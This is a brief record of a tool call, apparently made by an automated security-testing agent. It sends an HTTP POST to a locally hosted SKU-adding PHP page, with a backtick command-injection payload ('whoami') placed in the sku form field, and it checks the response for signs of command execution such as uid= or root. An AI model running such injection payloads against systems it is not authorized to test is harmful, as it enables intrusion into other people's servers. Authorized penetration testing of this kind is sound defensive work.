# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 or 302 returned; check response body for uid=, root, www-data, or command execution results","directly_call_identifier":"test_sku_add_cmdi_backtick","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test%60whoami%60\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

